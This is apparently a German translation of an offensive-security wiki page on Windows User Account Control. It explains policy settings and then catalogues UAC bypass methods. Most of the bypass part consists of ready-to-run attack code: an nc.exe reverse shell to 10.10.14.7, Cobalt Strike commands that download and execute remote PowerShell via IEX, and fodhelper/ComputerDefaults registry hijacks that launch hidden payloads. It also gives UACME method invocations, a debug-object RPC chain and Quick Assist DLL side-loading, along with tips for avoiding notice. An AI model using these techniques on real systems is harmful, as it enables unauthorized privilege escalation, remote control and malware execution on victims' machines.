# <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC – Benutzerkontensteuerung

{{#include ../../banners/hacktricks-training.md}}

## UAC

[Die Benutzerkontensteuerung (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) ist eine Funktion, die **eine Zustimmungsabfrage für Aktivitäten mit erhöhten Rechten** ermöglicht. Anwendungen haben unterschiedliche `integrity`stufen, und ein Programm mit einer **hohen Integritätsstufe** kann Aufgaben ausführen, die **das System potenziell gefährden könnten**. Wenn die UAC aktiviert ist, werden Anwendungen und Aufgaben immer **im Sicherheitskontext eines Nichtadministratorkontos ausgeführt** , es sei denn, ein Administrator autorisiert ausdrücklich, dass diese Anwendungen bzw. Aufgaben mit Administratorrechten auf das System zugreifen dürfen. Es handelt sich um eine Komfortfunktion, die Administratoren vor unbeabsichtigten Änderungen schützt, aber nicht als Sicherheitsgrenze gilt.<sup>[[2]](#references)</sup>

Weitere Informationen zu Integritätsstufen:


{{#ref}}
../windows-local-privilege-escalation/integrity-levels.md
{{#endref}}

Wenn UAC aktiviert ist, erhält ein Administratorkonto zwei Tokens: ein Standardbenutzertoken zum Ausführen gewöhnlicher Aktionen mit mittlerer Integrität sowie ein Token mit Administratorrechten.

Diese [Seite](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) erläutert ausführlich die Funktionsweise der UAC und behandelt den Anmeldevorgang, die Benutzererfahrung, und die UAC-Architektur.<sup>[[2]](#references)</sup> Administratoren können Sicherheitsrichtlinien verwenden, um die Funktionsweise der UAC für ihre Organisation lokal zu konfigurieren (mit secpol.msc), oder sie in einer Active-Directory-Domänenumgebung über Gruppenrichtlinienobjekte (GPOs) zu konfigurieren und bereitzustellen. Die verschiedenen Einstellungen werden [hier](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings) ausführlich erläutert. Für die UAC gibt es 10 Gruppenrichtlinieneinstellungen. Die folgende Tabelle enthält weitere Einzelheiten:

| Gruppenrichtlinieneinstellung                                                                                                                                                                                                                                                                                                                                                           | Registrierungsschlüssel                | Standardeinstellung                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------- | ------------------------------------------------------------ |
| [Benutzerkontensteuerung: Administratorgenehmigungsmodus für das integrierte Administratorkonto](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-admin-approval-mode-for-the-built-in-administrator-account)                                                                                                           | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\FilterAdministratorToken`   | `0` (Deaktiviert)                                             |
| [Benutzerkontensteuerung: Verhalten der Eingabeaufforderung zur Rechteerweiterung für Administratoren im Administratorgenehmigungsmodus](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-administrators-in-admin-approval-mode)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` | `5` (Zustimmungsabfrage für Nicht-Windows-Binärdateien auf dem sicheren Desktop) |
| [Benutzerkontensteuerung: Verhalten der Eingabeaufforderung zur Rechteerweiterung für Standardbenutzer](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-standard-users)                                                                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorUser`  | `1` (Anmeldeinformationen auf dem sicheren Desktop abfragen)         |
| [Benutzerkontensteuerung: Anwendungsinstallationen erkennen und zur Rechteerweiterung auffordern](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-detect-application-installations-and-prompt-for-elevation)                                                                                                 | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableInstallerDetection`   | `1` (Aktiviert; in Enterprise standardmäßig deaktiviert)           |
| [Benutzerkontensteuerung: Nur signierte und überprüfte ausführbare Dateien mit erhöhten Rechten ausführen](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-executables-that-are-signed-and-validated)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ValidateAdminCodeSignatures` | `0` (Deaktiviert)                                             |
| [Benutzerkontensteuerung: UIAccess-Anwendungen nur dann mit erhöhten Rechten ausführen, wenn sie an sicheren Speicherorten installiert sind](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-uiaccess-applications-that-are-installed-in-secure-locations)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableSecureUIAPaths`       | `1` (Aktiviert)                                              |
| [Benutzerkontensteuerung: Alle Administratoren im Admin-Genehmigungsmodus ausführen](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-run-all-administrators-in-admin-approval-mode)                                                                                                                            | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA`                  | `1` (Aktiviert)                                              |
| [Benutzerkontensteuerung: UIAccess-Anwendungen erlauben, ohne Verwendung des sicheren Desktops zur Erhöhung von Berechtigungen aufzufordern](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-allow-uiaccess-applications-to-prompt-for-elevation-without-using-the-secure-desktop)                                   | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableUIADesktopToggle`     | `0` (Deaktiviert)                                             |
| [Benutzerkontensteuerung: Bei der Aufforderung zur Erhöhung von Berechtigungen zum sicheren Desktop wechseln](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-switch-to-the-secure-desktop-when-prompting-for-elevation)                                                                               | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\PromptOnSecureDesktop`      | `1` (Aktiviert)                                              |
| [Benutzerkontensteuerung: Fehler beim Schreiben in Dateien und Registrierung auf benutzerspezifische Speicherorte umleiten](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-virtualize-file-and-registry-write-failures-to-per-user-locations)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableVirtualization`       | `1` (Aktiviert)                                              |

### <span class="translation-source-anchor" id="policies-for-installing-software-on-windows"></span>Richtlinien für die Installation von Software unter Windows

Die **lokalen Sicherheitsrichtlinien** (auf den meisten Systemen „secpol.msc“) sind standardmäßig so konfiguriert, dass sie **Softwareinstallationen durch Nicht-Administratoren verhindern**. Das bedeutet: Selbst wenn ein Nicht-Administrator das Installationsprogramm für Ihre Software herunterladen kann, kann er es ohne ein Administratorkonto nicht ausführen.

### <span class="translation-source-anchor" id="registry-keys-to-force-uac-to-ask-for-elevation"></span>Registrierungsschlüssel, die eine Aufforderung der Benutzerkontensteuerung zur Erhöhung von Berechtigungen erzwingen

Als Standardbenutzer ohne Administratorrechte können Sie dafür sorgen, dass die **Benutzerkontensteuerung beim Standardkonto zur Eingabe von Anmeldeinformationen auffordert** , wenn es bestimmte Aktionen auszuführen versucht. Dazu müssten bestimmte **Registrierungsschlüssel** geändert werden, wofür Administratorrechte erforderlich sind, sofern es keinen **UAC-Bypass** gibt oder der Angreifer bereits als Administrator angemeldet ist.

Selbst wenn der Benutzer zur Gruppe **Administratoren** gehört, zwingen diese Änderungen ihn dazu, **seine Kontodaten erneut einzugeben** , um Verwaltungsaktionen auszuführen.

**In der Praxis ist dies nur dann nützlich, wenn Sie bereits über ein Token mit erhöhten Rechten, einen UAC-Bypass oder eine Fehlkonfiguration verfügen, mit der Sie diese Schlüssel ändern können; andernfalls wird der Schreibvorgang in der Registrierung selbst blockiert.**

Die Registrierungsschlüssel und Einträge, die Sie ändern müssen, lauten wie folgt (mit ihren Standardwerten in Klammern):

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`:
  - `ConsentPromptBehaviorUser` = 1 (3)
  - `ConsentPromptBehaviorAdmin` = 1 (5)
  - `PromptOnSecureDesktop` = 1 (1)

Dies lässt sich auch manuell über das Tool „Lokale Sicherheitsrichtlinie“ erledigen. Nach der Änderung werden Benutzer bei Verwaltungsaktionen aufgefordert, ihre Anmeldeinformationen erneut einzugeben.

### <span class="translation-source-anchor" id="note"></span>Hinweis

**Die Benutzerkontensteuerung ist keine Sicherheitsgrenze.** Daher können Standardbenutzer ihre Konten nicht verlassen und ohne einen Exploit zur lokalen Rechteausweitung Administratorrechte erlangen.

### <span class="translation-source-anchor" id="ask-for-full-computer-access-to-a-user"></span>Einen Benutzer um „vollen Zugriff auf den Computer“ bitten

```powershell
hostname | Set-Clipboard
Enable-PSRemoting -SkipNetworkProfileCheck -Force

cd C:\Users\hacedorderanas\Desktop
New-PSSession -Name "Case ID: 1527846" -ComputerName hostname
Enter-PSSession -ComputerName hostname
```

### <span class="translation-source-anchor" id="uac-privileges"></span>UAC-Berechtigungen

- Der geschützte Modus von Internet Explorer verwendet Integritätsprüfungen, um zu verhindern, dass Prozesse mit hoher Integritätsstufe (z. B. Webbrowser) auf Daten mit niedriger Integritätsstufe (z. B. den Ordner für temporäre Internetdateien) zugreifen. Dazu wird der Browser mit einem Token niedriger Integritätsstufe ausgeführt. Wenn der Browser versucht, auf Daten in der Zone mit niedriger Integritätsstufe zuzugreifen, überprüft das Betriebssystem die Integritätsstufe des Prozesses und gewährt den Zugriff entsprechend. Diese Funktion hilft zu verhindern, dass Angriffe zur Remotecodeausführung auf vertrauliche Daten auf dem System zugreifen.
- Wenn sich ein Benutzer bei Windows anmeldet, erstellt das System ein Zugriffstoken, das eine Liste der Berechtigungen des Benutzers enthält. Berechtigungen sind als Kombination aus den Rechten und Fähigkeiten eines Benutzers definiert. Das Token enthält außerdem eine Liste der Anmeldeinformationen des Benutzers, die zur Authentifizierung des Benutzers am Computer und bei Ressourcen im Netzwerk verwendet werden.

### <span class="translation-source-anchor" id="autoadminlogon"></span>Automatische Anmeldung

Um Windows so zu konfigurieren, dass beim Start automatisch ein bestimmter Benutzer angemeldet wird, legen Sie den **Registrierungsschlüssel `AutoAdminLogon` fest**. Dies ist für Kiosk-Umgebungen oder zu Testzwecken nützlich. Verwenden Sie diese Einstellung nur auf sicheren Systemen, da das Kennwort dadurch in der Registrierung offengelegt wird.

Legen Sie die folgenden Schlüssel mit dem Registrierungs-Editor oder `reg add` fest:

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`:
  - `AutoAdminLogon` = 1
  - `DefaultUsername` = Benutzername
  - `DefaultPassword` = Kennwort

Um das normale Anmeldeverhalten wiederherzustellen, setzen Sie `AutoAdminLogon` auf 0.

## <span class="translation-source-anchor" id="uac-bypass"></span>UAC umgehen

> [!TIP]
> Beachten Sie, dass das Umgehen der UAC unkompliziert ist, wenn Sie grafischen Zugriff auf das Zielsystem haben: Sie können einfach auf „Ja“ klicken, wenn die UAC-Eingabeaufforderung angezeigt wird

Das Umgehen der UAC ist in folgender Situation erforderlich: **Die UAC ist aktiviert, Ihr Prozess wird in einem Kontext mittlerer Integrität ausgeführt und Ihr Benutzer gehört zur Administratorengruppe**.

Wichtig ist, dass sich die UAC **bei der höchsten Sicherheitsstufe (Immer) deutlich schwieriger umgehen lässt als bei den anderen Stufen (Standard).**

### <span class="translation-source-anchor" id="fast-triage-from-a-medium-integrity-shell"></span>Schnelle Erstprüfung in einer Shell mit mittlerer Integritätsstufe

Bevor Sie einen Umgehungsversuch unternehmen, prüfen Sie, ob die Situation passt, und ordnen Sie den Host-Build bekannten funktionierenden Methoden zu:

```powershell
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR"
schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

Praktische Hinweise:
- Wenn `EnableLUA=0` gilt, benötigen Sie keine Umgehungsmethode: Jedes Admin-Token kann direkt hohe Integrität anfordern.
- `ConsentPromptBehaviorAdmin=2` oder `5` ist das häufige Szenario für automatisches Erhöhen von Berechtigungen bzw. COM-basierte Umgehungsmethoden.
- `Always Notify` legt die Messlatte höher. Sie sollten dennoch den konkreten Build testen, statt von einem Fehlschlag auszugehen: UACME führt auch für moderne Windows-Builds noch einige mit `AlwaysNotify compatible` Methoden auf.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="uac-disabled"></span>UAC deaktiviert

Wenn UAC bereits deaktiviert ist (`ConsentPromptBehaviorAdmin` ist **`0`**), kannst du mit etwas wie dem Folgenden **eine Reverse Shell mit Administratorrechten ausführen** (hohe Integritätsstufe):

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

#### <span class="translation-source-anchor" id="uac-bypass-with-token-duplication"></span>UAC-Umgehung durch Token-Duplizierung

- [https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/](https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/)
- [https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html](https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html)

### <span class="translation-source-anchor" id="local-rpc--reusable-debug-object"></span>Lokales RPC + wiederverwendbares Debugobjekt

Die lokale RPC-Schnittstelle von AppInfo `201ef99a-7fa0-444c-9399-19ba84f12a1a` kann einen Prozess mit aktiviertem Debugging erstellen. Mit Debugging erstellte Prozesse auf demselben Thread teilen sich das Debugobjekt des Threads; ein Debugereignis bei der Prozesserstellung enthält ein Prozesshandle mit Vollzugriff, selbst wenn das RPC-Ergebnis selbst nur eingeschränkten Zugriff gewährt. Dadurch wird die Wiederverwendung des Debugobjekts zu einem UAC-Primitiv für ein Mitglied der Administratorengruppe mit mittlerer Integritätsstufe.<sup>[[11]](#references)[[12]](#references)</sup>

Eine praktische Angriffskette sieht so aus:<sup>[[11]](#references)[[12]](#references)</sup>

1. Rufe die lokale RPC-Methode auf (direkt oder über `NdrAsyncClientCall`), um einen nicht erhöhten Wegwerfprozess mit aktiviertem Debugging zu erstellen.
2. Frage `ProcessDebugObjectHandle` mit `NtQueryInformationProcess` ab, trenne das Objekt mit `NtRemoveProcessDebug`, behalte es und beende den Wegwerfprozess.
3. Verwende dieselbe RPC-Schnittstelle, um einen vertrauenswürdigen, automatisch erhöhten Prozess zu erstellen, und ordne dann das gespeicherte Objekt dem aufrufenden Thread über `DbgUiSetThreadDebugObject` zu.
4. Rufe `WaitForDebugEvent` auf und übernimm das Prozesshandle aus `CREATE_PROCESS_DEBUG_EVENT`; dupliziere es mit `NtDuplicateObject`, bevor du fortfährst.
5. Übergib das duplizierte Handle an `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)` und starte die Nutzlast mit einer erweiterten Startinformationsstruktur. Dadurch wird sowohl der Kontext des erhöhten Prozesses wiederverwendet als auch dem Kindprozess eine vertrauenswürdig wirkende Eltern-Kind-Beziehung gegeben.

Suche nach der kurzen Abfolge statt nur nach der automatisch erhöhten Binärdatei: lokale AppInfo-RPC-Prozesserstellung, Abfragen von `ProcessDebugObjectHandle`, Trennen und erneutes Zuordnen des Debuggers, ein unmittelbar folgendes Debugereignis bei der Prozesserstellung, Handle-Duplizierung, und einem Kindprozess, dessen aufgezeichneter Elternprozess nicht mit dem Prozess übereinstimmt, der die Erstellungs-APIs aufgerufen hat.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="very-basic-uac-bypass-full-file-system-access"></span>**Sehr** einfache UAC-„Umgehung“ (vollständiger Dateisystemzugriff)

Wenn du eine Shell mit einem Benutzer hast, der Mitglied der Administratorengruppe ist, kannst du die SMB-Freigabe **C$ einbinden** (Dateisystem) auf einem neuen lokalen Laufwerk und erhältst **Zugriff auf alles im Dateisystem** (sogar auf den Administrator-Ordner).

> [!WARNING]
> **Sieht so aus, als würde dieser Trick nicht mehr funktionieren**

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### <span class="translation-source-anchor" id="uac-bypass-with-cobalt-strike"></span>UAC-Umgehung mit Cobalt Strike

Die Cobalt-Strike-Techniken funktionieren nur, wenn UAC nicht auf die höchste Sicherheitsstufe eingestellt ist.

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

**Empire** und **Metasploit** bieten ebenfalls mehrere Module zur **Umgehung** von **UAC**.

### <span class="translation-source-anchor" id="elevated-com-interfaces-icmluautil--cmstplua"></span>Erhöhte COM-Schnittstellen (`ICMLuaUtil` / `CMSTPLUA`)

Automatisch erhöhte COM-Objekte sind auch in aktuellen Builds eine praktische UAC-Angriffsfläche. `ICMLuaUtil` wird von UACME weiterhin als auf aktuellen Windows-Versionen funktionierend geführt, und offensive Tools passen `CMSTPLUA` kontinuierlich an, indem sie einen interaktiven Desktopprozess, 64-Bit-Ausführung und manchmal auch PEB-/Prozess-Täuschung kombinieren, bevor sie den COM-Elevation-Moniker aufrufen.<sup>[[3]](#references)</sup>

Praktische Tipps:
- Bevorzugen Sie einen **64-Bit** -Prozess in der **interaktiven Sitzung** des Benutzers (üblicherweise `explorer.exe` oder einen untergeordneten Prozess davon).
- Wenn eine einfache Shell fehlschlägt, versuchen Sie es erneut mit einer BOF- oder UACME-Implementierung statt mit einem naiven `CreateProcess`-Wrapper.
- Rechnen Sie damit, dass die Ausführung des untergeordneten Prozesses in einem **separaten Prozess mit erhöhten Rechten** erfolgt; viele BOFs erhöhen nicht direkt die Rechte des aktuellen Beacons.

### KRBUACBypass

Dokumentation und Tool unter [https://github.com/wh0amitz/KRBUACBypass](https://github.com/wh0amitz/KRBUACBypass)

### UAC-Bypass-Exploits

[**UACME**](https://github.com/hfiref0x/UACME) ist eine Sammlung von UAC-Bypass-Techniken. Kompilieren Sie es mit Visual Studio oder MSBuild; beim Build werden mehrere ausführbare Dateien erstellt (zum Beispiel `Source\Akagi\output\x64\Debug\Akagi.exe`). Wählen Sie daher die Methode, die zum Ziel-Build passt.<sup>[[3]](#references)</sup>\
Vorsicht: Einige Bypass-Methoden starten sichtbare Programme oder Eingabeaufforderungen, die den Benutzer alarmieren können.<sup>[[3]](#references)</sup>

UACME gibt die **Buildversion an, ab der die jeweilige Technik funktioniert**.<sup>[[3]](#references)</sup> Sie können nach einer Technik suchen, die Ihre Versionen betrifft:

```powershell
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0
```

Auf [dieser](https://en.wikipedia.org/wiki/Windows_10_version_history) Seite finden Sie anhand der Buildversionen auch die Windows-Version `1607`.

Ein praktikabler Ablauf besteht darin, zunächst den **Host-Build zu ermitteln** und erst dann die passende Methode auszuführen:

```cmd
python main.py --scan uac
Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- `WinPwnage` vergleicht den lokalen Build schnell mit seinen bekannten UAC-Methoden. So lassen sich wirkungslose PoCs rasch aussortieren.<sup>[[4]](#references)</sup>
- `UACME` ist nach wie vor der beste öffentlich verfügbare Katalog, um einen Bypass einem bestimmten Build zuzuordnen. Version 3.7.1 ergänzte die Methoden 83–85, während die vorherige Version bestehende Methoden erneut unter **Windows 11 25H2** testete. Prüfen Sie die Methodentabelle und die Versionshinweise erneut, statt anzunehmen, dass ein älterer PoC unverändert weiterhin funktioniert.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="always-notify-capable-wnfuiaccess-chains-uacme-371"></span>WNF-/UIAccess-Ketten, die mit „Immer benachrichtigen“ funktionieren (UACME 3.7.1)

`Always Notify` macht nicht jeden UAC-Bypass unmöglich. UACME 3.7.1 implementiert drei neue x64-Methoden, die vom Benutzer kontrollierbare Umgebungs-/Protokollzustände mit dem Verhalten erhöhter geplanter Tasks oder UIAccess kombinieren und alle als `AlwaysNotify compatible` kennzeichnen:<sup>[[3]](#references)[[9]](#references)</sup>

- **83 — UnifiedConsent:** Leiten Sie `SystemRoot` um, damit der durch WNF ausgelöste `\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask` das erhöhte `taskhostw.exe` dazu bringt, `unifiedconsent.dll` per Side-Loading zu laden. UACME führt die Methode ab Windows 10, Build 19041, auf.
- **84 — TabTip:** Verwenden Sie denselben Umgebungsvariablen-Mechanismus mit UIAccess-`TabTip.exe`. Je nach Build lädt dieser `windows.storage.dll`, `ApplicationTargetedFeatureDatabase.dll` oder `rsaenh.dll`. Wechseln Sie anschließend vom resultierenden UIAccess-Kontext mit hoher Integrität aus weiter. UACME führt die Methode ab Windows 8.1 / Server 2016 auf.
- **85 — Narrator:** Übernehmen Sie das benutzerspezifische Protokoll `feedback-hub`, steuern Sie Narrator mit `Alt+CapsLock+F` und starten Sie dann eine beschreibbare Kopie von `osk.exe`, die `OskSupport.dll` per Side-Loading lädt. Dafür ist ein interaktiver Desktop erforderlich. UACME führt die Methode ab Windows 10 1809 / Server 2019 auf.

Erstellen Sie die Payload-Einheiten und Akagi wie in der UACME-Dokumentation beschrieben und rufen Sie dann die passende Methodennummer auf (der optionale Befehl lautet standardmäßig `cmd.exe`):

```cmd
Akagi64.exe 83 C:\Windows\System32\cmd.exe
Akagi64.exe 84 C:\Windows\System32\cmd.exe
Akagi64.exe 85 C:\Windows\System32\cmd.exe
```

Die Methoden 84 und 85 setzen UIAccess bzw. eine Desktop-Interaktion voraus. Erwarten Sie daher nicht, dass sie unverändert in Sitzung 0 oder aus einer nicht interaktiven Service-Shell funktionieren. Alle drei manipulieren Umgebungs-/Protokollzustände und legen DLLs ab. Prüfen Sie die Implementierung und entfernen Sie diese Artefakte nach dem Test.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="quick-assist-webview2-loader-override-always-notify"></span>Quick Assist: WebView2-Loader-Override (Immer benachrichtigen)

Bei der klassischen UAC kann die signierte UIAccess-Datei `QuickAssist.exe` selbst bei **Immer benachrichtigen** ohne Zustimmungsaufforderung gestartet werden. Ihr WebView2-Loader akzeptiert die benutzerspezifische Überschreibung `HKCU\Software\Policies\Microsoft\Edge\WebView2\BrowserExecutableFolder` mit einem Zeichenfolgenwert für `QuickAssist.exe`, der auf den ausgewählten Ordner verweist. Enthält dieser Ordner eine Angreifer-DLL unter `EBWebView\x64\EmbeddedBrowserWebView.dll` (oder `x86` bei einem 32-Bit-Build), wird die DLL im UIAccess-Prozess mit hoher Integritätsstufe geladen. Dies ist **noch kein Administratortoken**: Um Administratorrechte zu erlangen, wechseln Sie in einen vorhandenen Prozess mit hoher Integritätsstufe, der ein Fenster auf demselben Desktop besitzt, oder starten Sie eine zugängliche Aufgabe mit erhöhten Rechten, die einen solchen Prozess erstellt, mithilfe des [UIAccess-Workflows für Fenster-Hooks/Prozesshandles](../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md#why-uiaccess-enables-an-admin-protection-escape).<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Der ursprüngliche PoC bündelt die WebView2-DLL und die Versionsressource, schreibt die temporäre Überschreibung, startet `ms-quick-assist:` und entfernt anschließend seine Artefakte. Erstellen Sie den PoC und seine Beispiel-DLL und testen Sie sie anschließend in einer interaktiven Clientsitzung mit installiertem Quick Assist und WebView2; Methode **81** in UACME ist eine weitere Implementierung. Gehen Sie nicht davon aus, dass dies mit aktuellen Builds von **Administrator Protection** funktioniert: Microsoft hat UIAccess-Starts so geändert, dass ein gefiltertes Shadow-Administrator-Token verwendet wird, wodurch die Voraussetzung eines gemeinsam genutzten Benutzerprofils für diese Loader-Überschreibung entfällt.<sup>[[17]](#references)[[3]](#references)[[19]](#references)</sup>

```cmd
QuickAssist_UAC_Bypass.exe OskSupport.dll
```

### <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack"></span>UAC-Umgehung – fodhelper.exe (Registry-Hijacking)

Die vertrauenswürdige Binärdatei `fodhelper.exe` wird unter modernen Windows-Versionen automatisch mit erhöhten Rechten ausgeführt. Beim Start fragt sie den folgenden benutzerspezifischen Registrierungspfad ab, ohne das Verb `DelegateExecute` zu überprüfen. Wird dort ein Befehl hinterlegt, kann ein Prozess mit mittlerer Integritätsstufe (Benutzer ist Mitglied der Administratoren) ohne UAC-Abfrage einen Prozess mit hoher Integritätsstufe starten.

Von fodhelper abgefragter Registrierungspfad:
```text
HKCU\Software\Classes\ms-settings\Shell\Open\command
```

<details>
<summary>PowerShell-Schritte (Payload festlegen, dann auslösen)</summary>

```powershell
# Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability
C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition"

# 1) Create the vulnerable key and values
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null

# 2) Set default command to your payload (example: reverse shell or cmd)
# Replace <BASE64_PS> with your base64-encoded PowerShell (or any command)
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -e <BASE64_PS>" -Force

# 3) Trigger auto-elevation
Start-Process -FilePath "C:\\Windows\\System32\\fodhelper.exe"

# 4) (Recommended) Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open" -Recurse -Force
```

</details>
Notes:
- Funktioniert, wenn der aktuelle Benutzer Mitglied der Administratoren ist und die UAC-Stufe auf dem Standardwert oder einer weniger restriktiven Einstellung steht (nicht „Immer benachrichtigen“ mit zusätzlichen Einschränkungen).
- Verwenden Sie den Pfad `sysnative`, um unter 64-Bit-Windows aus einem 32-Bit-Prozess eine 64-Bit-Version von PowerShell zu starten.
- Als Payload kann ein beliebiger Befehl dienen (PowerShell, cmd oder ein EXE-Pfad). Vermeiden Sie für unauffälliges Vorgehen Dialogfenster.

#### <span class="translation-source-anchor" id="computerdefaultsexe-trigger-for-the-same-ms-settings-handler"></span>Auslösen über `ComputerDefaults.exe` für denselben Handler `ms-settings`

`ComputerDefaults.exe` löst dieselbe benutzerspezifische `ms-settings\Shell\Open\command`-Zuordnung auf wie `fodhelper.exe`.<sup>[[13]](#references)[[14]](#references)</sup> Nachdem Sie oben den Standardbefehl und den leeren Wert `DelegateExecute` festgelegt haben, verwenden Sie `Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"` als alternatives Auslösungsverfahren; richten Sie die Registrierung nicht erneut ein.<sup>[[13]](#references)[[14]](#references)</sup> Die Voraussetzungen hinsichtlich des Administrators mit mittlerer Integritätsstufe und der UAC-Richtlinie aus den obigen Hinweisen zu `fodhelper.exe` gelten weiterhin.<sup>[[2]](#references)[[3]](#references)</sup> UACME führt dieses Auslösungsverfahren ab Windows 10 RS4 (Build 17134) auf. Überprüfen Sie es daher auf dem Zielbuild.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="curverextension-hijack-variant-hkcu-only"></span>CurVer-/Erweiterungs-Hijacking-Variante (nur HKCU)

Aktuelle Beispiele für den Missbrauch von `fodhelper.exe` umgehen `DelegateExecute` und **leiten stattdessen die ProgID `ms-settings` über den benutzerspezifischen Wert `CurVer` um** . Die automatisch mit erhöhten Rechten gestartete Binärdatei löst den Handler weiterhin unter `HKCU` auf; zum Anlegen der Schlüssel ist daher kein Administratortoken erforderlich:<sup>[[5]](#references)</sup>

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload
New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force

Start-Process "C:\\Windows\\System32\\fodhelper.exe"   # auto-elevates and runs rKXujm.exe
```

